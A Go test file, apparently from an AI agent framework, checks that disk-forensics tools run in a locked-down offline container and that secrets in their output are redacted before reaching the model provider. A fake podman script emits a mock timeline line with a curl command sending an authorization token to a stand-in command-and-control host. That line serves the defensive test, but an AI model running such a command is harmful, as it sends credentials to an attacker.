package boot

import (
	"bytes"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"
	"sync"
	"testing"

	"reasonix/internal/base/testenv"
)

// disk_inspect & plaso_timeline are in the read-only triage compositions &
// operator, & in no composition that is active or changes devices.
func TestDiskForensicsToolsAreInTriageAndOperator(t *testing.T) {
	for _, name := range []string{"disk_inspect", "plaso_timeline"} {
		for _, comp := range []string{"builtin:sec-triage", "builtin:operator"} {
			if !bytes.Contains(providerRequestFor(t, comp), []byte(`"name":"`+name+`"`)) {
				t.Errorf("%s lacks %s", comp, name)
			}
		}
		for _, comp := range []string{"", "builtin:net-diag", "builtin:net-change"} {
			if bytes.Contains(providerRequestFor(t, comp), []byte(`"name":"`+name+`"`)) {
				t.Errorf("composition %q carries %s", comp, name)
			}
		}
	}
}

// Both tools run through the real boot assembly in builtin:sec-triage, hand the
// runtime a hardened offline invocation that maps the host user, & what comes
// back is redacted before the provider sees it.
func TestDiskForensicsToolsReachProviderRedacted(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("shell fake podman helper is unix-only")
	}
	const leak = "ghp_1234567890abcdefghijklmnopqrstuv"

	binDir := testenv.TempDir(t)
	argsDir := filepath.Join(binDir, "calls")
	if err := os.MkdirAll(argsDir, 0o755); err != nil {
		t.Fatal(err)
	}
	script := fmt.Sprintf(`#!/bin/sh
if [ "$1" = "image" ] && [ "$2" = "inspect" ]; then
  echo '[{"Id":"sha256:fake"}]'
  exit 0
fi
printf '%%s\n' "$@" > %q/call.$$
case " $* " in
  *" --entrypoint fls "*)
    printf 'd/d 11:\tbackup\nr/r 14:\tbackup/deploy-%s.sh\n'
    ;;
  *)
    printf 'datetime,timestamp_desc,parser,display_name,message\n2026-03-01T10:00:00.000000+00:00,Creation Time,filestat,EXT:/backup,curl -H Authorization:%s https://c2.example/beacon\n'
    ;;
esac
`, argsDir, leak, leak)
	if err := os.WriteFile(filepath.Join(binDir, "podman"), []byte(script), 0o755); err != nil {
		t.Fatal(err)
	}
	t.Setenv("PATH", binDir+string(os.PathListSeparator)+os.Getenv("PATH"))

	calls := []string{
		`{"image":"evidence/disk.img","op":"fls","offset":2048,"recursive":true}`,
		`{"image":"evidence/disk.img","parsers":"filestat","after":"2026-01-01"}`,
	}
	names := []string{"disk_inspect", "plaso_timeline"}
	var mu sync.Mutex
	var bodies [][]byte
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		body, _ := io.ReadAll(r.Body)
		mu.Lock()
		bodies = append(bodies, body)
		n := len(bodies)
		mu.Unlock()
		w.Header().Set("Content-Type", "text/event-stream")
		if n <= len(calls) {
			_, _ = io.WriteString(w, fmt.Sprintf(`data: {"choices":[{"index":0,"delta":{"tool_calls":[{"index":0,"id":"disk-%d","type":"function","function":{"name":%q,"arguments":%s}}]},"finish_reason":"tool_calls"}]}`+"\n\n", n, names[n-1], strconv.Quote(calls[n-1])))
			return
		}
		_, _ = io.WriteString(w, "data: {\"choices\":[{\"delta\":{\"content\":\"Done.\"},\"finish_reason\":\"stop\"}]}\n\n")
	}))
	defer srv.Close()

	home, root := compositionTestWorkspace(t, "openai")
	writeFile(t, root, "reasonix.toml", fmt.Sprintf("default_model = \"test-model\"\n[[providers]]\nname=\"test-model\"\nkind=\"openai\"\nbase_url=%q\nmodel=\"x\"\n", srv.URL+"/v1"))
	writeFile(t, root, "evidence/disk.img", "FAKE_DISK_IMAGE_BYTES")
	writeFile(t, home, "config.toml", "[sift.disk]\nruntime = \"podman\"\ntsk_image = \"local/tsk:test\"\nplaso_image = \"local/plaso:test\"\nmemory = \"4g\"\ncpus = \"2\"\n")
	approveWorkspaceAt(t, home, root)

	ctrl, err := Build(t.Context(), Options{Home: home, WorkspaceRoot: root, AgentComposition: "builtin:sec-triage", resolvedShell: pinnedEffectShell()})
	if err != nil {
		t.Fatal(err)
	}
	ctrl.EnsureSessionPath()
	err = ctrl.RunTurn(t.Context(), "List the files in evidence/disk.img, then build a timeline.")
	ctrl.Close()
	if err != nil {
		t.Fatal(err)
	}

	entries, err := os.ReadDir(argsDir)
	if err != nil || len(entries) != 2 {
		t.Fatalf("fake podman ran %d times (%v), want 2", len(entries), err)
	}
	var all []string
	for _, e := range entries {
		b, _ := os.ReadFile(filepath.Join(argsDir, e.Name()))
		all = append(all, string(b))
	}
	for _, args := range all {
		for _, want := range []string{"--pull\nnever", "--network\nnone", "--read-only", "HOME=/tmp", "--cap-drop\nALL", "no-new-privileges", "dst=/evidence/image,readonly"} {
			if !strings.Contains(args, want) {
				t.Errorf("podman args missing %q:\n%s", want, args)
			}
		}
		if os.Getuid() > 0 && (!strings.Contains(args, "--user\n"+strconv.Itoa(os.Getuid())+":") || !strings.Contains(args, "--userns\nkeep-id")) {
			t.Errorf("the host user is not mapped into the container:\n%s", args)
		}
	}
	joined := strings.Join(all, "\n")
	for _, want := range []string{"--entrypoint\nfls\nlocal/tsk:test\n-o\n2048\n-r\n-p\n/evidence/image", "--entrypoint\nsh\nlocal/plaso:test\n-c\n", "date >= DATETIME('2026-01-01T00:00:00')"} {
		if !strings.Contains(joined, want) {
			t.Errorf("podman calls missing %q:\n%s", want, joined)
		}
	}

	mu.Lock()
	defer mu.Unlock()
	if len(bodies) < 3 {
		t.Fatalf("expected 3 provider calls, got %d", len(bodies))
	}
	if !bytes.Contains(bodies[1], []byte("deploy-")) || !bytes.Contains(bodies[2], []byte("c2.example/beacon")) {
		t.Fatalf("tool output is missing from the provider requests:\n%s\n---\n%s", bodies[1], bodies[2])
	}
	for i, body := range bodies[1:] {
		if bytes.Contains(body, []byte(leak)) {
			t.Fatalf("planted secret leaked unredacted in provider request %d:\n%s", i+2, body)
		}
		if !bytes.Contains(body, []byte("[REDACTED:")) {
			t.Fatalf("expected a redaction placeholder in provider request %d:\n%s", i+2, body)
		}
	}
}
